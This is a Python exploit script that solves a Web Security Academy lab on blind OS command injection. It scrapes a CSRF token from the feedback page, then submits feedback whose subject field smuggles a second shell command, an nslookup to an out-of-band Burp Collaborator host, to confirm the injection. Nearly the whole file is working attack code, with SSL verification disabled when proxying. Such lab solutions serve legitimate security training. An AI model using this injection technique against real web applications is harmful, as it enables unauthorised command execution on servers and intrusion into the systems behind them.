# python os_command_injection_solution_4.py -t https://0aad0056048a31a7802817ff00ac002f.web-security-academy.net/ -b 8bkn3p2mle0ai2sgax9o7hhkkbq2es2h.oastify.com --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class OSCommandInjectionExploit:
    def __init__(self, target_url, burp_collaborator, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()
        self.burp_collaborator = burp_collaborator

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def exploit(self):
        get_feedback_url = self.url + '/feedback'
        res_get_feedback = self.session.get(get_feedback_url)

        csrf_token = self.extract_csrf_token(res_get_feedback.text)

        post_feedback_url = self.url + '/feedback/submit'
        post_feedback_data = {
            "csrf": csrf_token,
            "name": "test",
            "email": "test@gmail.com",
            "subject": f"test\"; nslookup {self.burp_collaborator} #", # Payload OS Command Injection
            "message": "test"
        }
        
        print(f"[-] Debug {post_feedback_data}")

        self.session.post(post_feedback_url, data=post_feedback_data)

        return None


def main():
    parser = argparse.ArgumentParser(description="Lab: Blind OS command injection with out-of-band interaction")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-b", "--burp-collaborator", required=True, help="Burp Collaborator URL (e.g. xxx.oastify.com)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = OSCommandInjectionExploit(args.target, args.burp_collaborator, args.proxy)

    exploit_bot.exploit()
    print(f"\n[*] Done exploit")

if __name__ == "__main__":
    main()